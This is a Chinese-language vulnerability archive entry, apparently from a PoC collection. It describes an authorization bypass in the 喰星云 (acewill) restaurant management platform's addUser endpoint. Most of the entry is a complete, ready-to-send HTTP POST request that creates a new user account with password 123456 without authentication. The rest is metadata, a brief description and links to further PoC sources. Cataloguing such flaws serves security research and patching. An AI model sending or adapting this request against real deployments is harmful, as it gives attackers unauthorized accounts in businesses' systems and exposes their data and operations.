---
title: 喰星云数字化餐饮服务系统 /chainsales/head/user/addUser 权限绕过漏洞
cve: ''
severity: 中危
type: 权限绕过
vendor: ''
product: 喰星云数字化餐饮服务系统
published: '2026-07-20'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/uwdVhqTbDrNj4FiYf2j0D046N7ULRD3zDRB_41cmLFurEefI7eUh45vfU1x9iBYo0mBdY1X-y-rKJkB0g6BgfI6Mb4VQbwYJ_I0hp1xsu3rSpwz5p4vIzZk0_zc0Sj7cYv8LucmeYGpFVj9H0bVftQ
references:
- https://cn-sec.com/archives/2941195.html
- https://github.com/admin772/POC/blob/main/%E5%96%B0%E6%98%9F%E4%BA%91-%E6%95%B0%E5%AD%97%E5%8C%96%E9%A4%90%E9%A5%AE%E6%9C%8D%E5%8A%A1%E7%B3%BB%E7%BB%9F/%E5%96%B0%E6%98%9F%E4%BA%91-%E6%95%B0%E5%AD%97%E5%8C%96%E9%A4%90%E9%A5%AE%E6%9C%8D%E5%8A%A1%E7%B3%BB%E7%BB%9Flistuser%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2848600.html
---

# 喰星云数字化餐饮服务系统 /chainsales/head/user/addUser 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uwdVhqTbDrNj4FiYf2j0D046N7ULRD3zDRB_41cmLFurEefI7eUh45vfU1x9iBYo0mBdY1X-y-rKJkB0g6BgfI6Mb4VQbwYJ_I0hp1xsu3rSpwz5p4vIzZk0_zc0Sj7cYv8LucmeYGpFVj9H0bVftQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：权限绕过
- **影响产品**：喰星云数字化餐饮服务系统
- **收录日期**：2026-07-20
- **PoC 状态**：Public

## 描述

喰星云数字化餐饮服务系统（acewill）是北京奥琦玮信息科技有限公司面向餐饮行业推出的数字化管理平台，涵盖用户管理、订单管理、菜品管理、会员营销、供应链管理等核心业务模块，专注于为连锁餐饮企业提供全链路数字化解决方案。其用户添加接口/chainsales/head/user/addUser存在权限绕过漏洞，攻击者可未授权添加任意用户账户。

## PoC

```http
POST /chainsales/head/user/addUser HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.6.23
Connection: close
Content-Length: 182
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Sec-Ch-Ua-Mobile: ?0

username=NdayTest&rname=&alias=&mobile=&sno=&invoice_sno=&department_name=&alipay_account=&emailtype=1&email=&emailpwd=&pwd=123456&repwd=123456&newusertype=1&lsid=10000&rlid%5B%5D=-2
```

独立文件：[`pocs/2026/2026_喰星云数字化餐饮服务系统-chainsales-head-user-adduser-权限绕过漏洞.http`](../../pocs/2026/2026_喰星云数字化餐饮服务系统-chainsales-head-user-adduser-权限绕过漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/2941195.html
- https://github.com/admin772/POC/blob/main/%E5%96%B0%E6%98%9F%E4%BA%91-%E6%95%B0%E5%AD%97%E5%8C%96%E9%A4%90%E9%A5%AE%E6%9C%8D%E5%8A%A1%E7%B3%BB%E7%BB%9F/%E5%96%B0%E6%98%9F%E4%BA%91-%E6%95%B0%E5%AD%97%E5%8C%96%E9%A4%90%E9%A5%AE%E6%9C%8D%E5%8A%A1%E7%B3%BB%E7%BB%9Flistuser%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2848600.html
